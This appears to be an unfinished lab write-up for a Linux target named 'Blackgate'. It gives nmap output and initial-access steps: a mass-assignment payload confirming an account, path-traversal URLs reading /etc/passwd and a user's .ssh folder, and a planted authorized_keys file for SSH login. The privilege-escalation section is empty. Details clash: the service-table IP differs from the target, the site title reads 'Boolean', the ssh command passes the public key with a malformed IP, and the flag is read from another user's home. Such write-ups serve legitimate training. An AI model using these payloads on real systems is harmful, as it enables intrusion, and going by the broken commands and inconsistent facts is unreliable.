# Blackgate

## 1. Machine Information
* **Target IP:** `192.168.x.231`
* **OS:** Linux
* **Difficulty:** Intermediate
- **Attack Summary:** 

---

## 2. Initial Access

- **Vulnerability Explanation:** 

- **Vulnerability Fix:** 

- **Steps to reproduce the attack:** 

## 3. Service Enumeration

| IP Address | Ports Open |
| :--- | :--- |
| `192.168.x.176` | TCP: 22, 80, 33017 |

```bash
nmap -sV -sC -A -T4 --open -p- 192.168.x.231 -oN nmap-192.168.x.231.txt
```

```text
# Nmap 7.99 scan initiated Thu Oct 22 03:36:59 2026 as: /usr/lib/nmap/nmap --privileged -sV -sC -A -T4 --open -p- -oN nmap-192.168.x.231.txt 192.168.162.231
Nmap scan report for 192.168.162.231
Host is up (0.043s latency).
Not shown: 65531 filtered tcp ports (no-response), 1 closed tcp port (reset)
Some closed ports may be reported as filtered due to --defeat-rst-ratelimit
PORT      STATE SERVICE VERSION
22/tcp    open  ssh     OpenSSH 7.9p1 Debian 10+deb10u2 (protocol 2.0)
| ssh-hostkey: 
|   2048 37:80:01:4a:43:86:30:c9:79:e7:fb:7f:3b:a4:1e:dd (RSA)
|   256 b6:18:a1:e1:98:fb:6c:c6:87:55:45:10:c6:d4:45:b9 (ECDSA)
|_  256 ab:8f:2d:e8:a2:04:e7:b7:65:d3:fe:5e:93:1e:03:67 (ED25519)
80/tcp    open  http
| fingerprint-strings: 
|   DNSStatusRequestTCP, DNSVersionBindReqTCP, GenericLines, Help, JavaRMI, Kerberos, LANDesk-RC, LDAPBindReq, LDAPSearchReq, LPDString, NCP, NotesRPC, RPCCheck, RTSPRequest, SIPOptions, SMBProgNeg, SSLSessionReq, TLSSessionReq, TerminalServer, TerminalServerCookie, WMSRequest, X11Probe, afp, giop, ms-sql-s, oracle-tns: 
|     HTTP/1.1 400 Bad Request
|   FourOhFourRequest, GetRequest, HTTPOptions: 
|     HTTP/1.0 403 Forbidden
|     Content-Type: text/html; charset=UTF-8
|_    Content-Length: 0
| http-title: Boolean
|_Requested resource was http://192.168.162.231/login
33017/tcp open  http    Apache httpd 2.4.38 ((Debian))
|_http-title: Development
|_http-server-header: Apache/2.4.38 (Debian)
1 service unrecognized despite returning data. If you know the service/version, please submit the following fingerprint at https://nmap.org/cgi-bin/submit.cgi?new-service :
SF-Port80-TCP:V=7.99%I=7%D=10/22%Time=6AD9231E%P=x86_64-pc-linux-gnu%r(Get
SF:Request,55,"HTTP/1\.0\x20403\x20Forbidden\r\nContent-Type:\x20text/html
SF:;\x20charset=UTF-8\r\nContent-Length:\x200\r\n\r\n")%r(HTTPOptions,55,"
SF:HTTP/1\.0\x20403\x20Forbidden\r\nContent-Type:\x20text/html;\x20charset
SF:=UTF-8\r\nContent-Length:\x200\r\n\r\n")%r(RTSPRequest,1C,"HTTP/1\.1\x2
SF:0400\x20Bad\x20Request\r\n\r\n")%r(X11Probe,1C,"HTTP/1\.1\x20400\x20Bad
SF:\x20Request\r\n\r\n")%r(FourOhFourRequest,55,"HTTP/1\.0\x20403\x20Forbi
SF:dden\r\nContent-Type:\x20text/html;\x20charset=UTF-8\r\nContent-Length:
SF:\x200\r\n\r\n")%r(GenericLines,1C,"HTTP/1\.1\x20400\x20Bad\x20Request\r
SF:\n\r\n")%r(RPCCheck,1C,"HTTP/1\.1\x20400\x20Bad\x20Request\r\n\r\n")%r(
SF:DNSVersionBindReqTCP,1C,"HTTP/1\.1\x20400\x20Bad\x20Request\r\n\r\n")%r
SF:(DNSStatusRequestTCP,1C,"HTTP/1\.1\x20400\x20Bad\x20Request\r\n\r\n")%r
SF:(Help,1C,"HTTP/1\.1\x20400\x20Bad\x20Request\r\n\r\n")%r(SSLSessionReq,
SF:1C,"HTTP/1\.1\x20400\x20Bad\x20Request\r\n\r\n")%r(TerminalServerCookie
SF:,1C,"HTTP/1\.1\x20400\x20Bad\x20Request\r\n\r\n")%r(TLSSessionReq,1C,"H
SF:TTP/1\.1\x20400\x20Bad\x20Request\r\n\r\n")%r(Kerberos,1C,"HTTP/1\.1\x2
SF:0400\x20Bad\x20Request\r\n\r\n")%r(SMBProgNeg,1C,"HTTP/1\.1\x20400\x20B
SF:ad\x20Request\r\n\r\n")%r(LPDString,1C,"HTTP/1\.1\x20400\x20Bad\x20Requ
SF:est\r\n\r\n")%r(LDAPSearchReq,1C,"HTTP/1\.1\x20400\x20Bad\x20Request\r\
SF:n\r\n")%r(LDAPBindReq,1C,"HTTP/1\.1\x20400\x20Bad\x20Request\r\n\r\n")%
SF:r(SIPOptions,1C,"HTTP/1\.1\x20400\x20Bad\x20Request\r\n\r\n")%r(LANDesk
SF:-RC,1C,"HTTP/1\.1\x20400\x20Bad\x20Request\r\n\r\n")%r(TerminalServer,1
SF:C,"HTTP/1\.1\x20400\x20Bad\x20Request\r\n\r\n")%r(NCP,1C,"HTTP/1\.1\x20
SF:400\x20Bad\x20Request\r\n\r\n")%r(NotesRPC,1C,"HTTP/1\.1\x20400\x20Bad\
SF:x20Request\r\n\r\n")%r(JavaRMI,1C,"HTTP/1\.1\x20400\x20Bad\x20Request\r
SF:\n\r\n")%r(WMSRequest,1C,"HTTP/1\.1\x20400\x20Bad\x20Request\r\n\r\n")%
SF:r(oracle-tns,1C,"HTTP/1\.1\x20400\x20Bad\x20Request\r\n\r\n")%r(ms-sql-
SF:s,1C,"HTTP/1\.1\x20400\x20Bad\x20Request\r\n\r\n")%r(afp,1C,"HTTP/1\.1\
SF:x20400\x20Bad\x20Request\r\n\r\n")%r(giop,1C,"HTTP/1\.1\x20400\x20Bad\x
SF:20Request\r\n\r\n");
Aggressive OS guesses: Linux 5.0 - 5.14 (98%), MikroTik RouterOS 7.2 - 7.5 (Linux 5.6.3) (98%), Linux 4.15 - 5.19 (94%), Linux 2.6.32 - 3.13 (93%), Linux 5.14 - 6.8 (93%), OpenWrt 22.03 (Linux 5.10) (93%), Linux 5.0 (92%), Linux 3.10 - 4.11 (91%), Linux 6.18 (91%), Linux 3.2 - 4.14 (90%)
No exact OS matches for host (test conditions non-ideal).
Network Distance: 4 hops
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

TRACEROUTE (using port 22/tcp)
HOP RTT      ADDRESS
1   43.19 ms 192.168.45.1
2   43.15 ms 192.168.45.254
3   43.61 ms 192.168.251.1
4   43.59 ms 192.168.162.231

OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
# Nmap done at Thu Oct 22 03:40:12 2026 -- 1 IP address (1 host up) scanned in 193.44 seconds
```

## 4. Initial Access - Path Traversal

1. Accessed the website, registered an account, and logged in. Intercepting the traffic with Burp Suite revealed that the email address was not yet verified ("confirmed": false)
    ![settings email](./assets/1-settings-email.png)

2. Confirmed the email via mass assignment by injecting `user[confirmed]=true`  into the `POST` body
    ```test
    user[email]=guest@abc.com&user[confirmed]=true&commit=Change email
    ```
    ![edit post](./assets/2-edit-POST.png)

3. Successfully logged in to the website.
    ![login](./assets/3-login.png)

4. Uploaded an arbitrary file and observed a change in the file path, indicating user-controlled path handling.
    ```text
    http://192.168.x.231/?cwd=&file=reverse.php&download=true
    ```
    ![upload-file](./assets/4-upload-file.png)

5. Testing confirmed a Path Traversal vulnerability that allowed reading the /etc/passwd file.
    ```text
    http://192.168.x.231/?cwd=../../../../../etc&file=passwd&download=true
    ```
    ![etc-passwd](./assets/5-etc-passwd.png)

6. Reading `/etc/passwd` identified `remi` as a potentially exploitable
    ![cat passwd](./assets/6-cat-passwd.png)

7. Able to access the `/home/remi/.ssh` directory.
    ```text
    http://192.168.x.231/?cwd=../../../../../home/remi/.ssh
    ```
    ![keys](./assets/7-home-remi-ssh.png)

8. Created an SSH key pair and uploaded the corresponding authorized_keys file to `/home/remi/.ssh`
    ```bash
    ssh-keygen -t ed25519 -f id_ed25519 -N ""
    cat id_ed25519.pub › authorized_keys
    chmod 600 id_ed25519
    ```
    ![create key](./assets/8-create-key.png)
    ![upload authorized_keys](./assets/9-upload-authorized_keys.png)

9. Accessed the target machine via SSH as remi using the generated private key.
    ```bash
    ssh remi@192.168.x231 -i id_ed25519.pub 
    ```
    ![connect-target](./assets/10-connect-target.png)

10. Local.txt value:
    ```bash
    cat /home/dennis/local.txt && whoami && id && hostname && ip addr show
    ```
    ![local](./assets/11-local.png)

---

## 5. Privilege Escalation
- **Explanation:** 

- **Vulnerability Fix:** 
   

- **Severity:** Critical

- **Steps to reproduce the attack:** 
   



---

## 6. Post-Exploitation

Proof.txt value:
```bash
cat /root/proof.txt && whoami && hostname && ip addr show
```

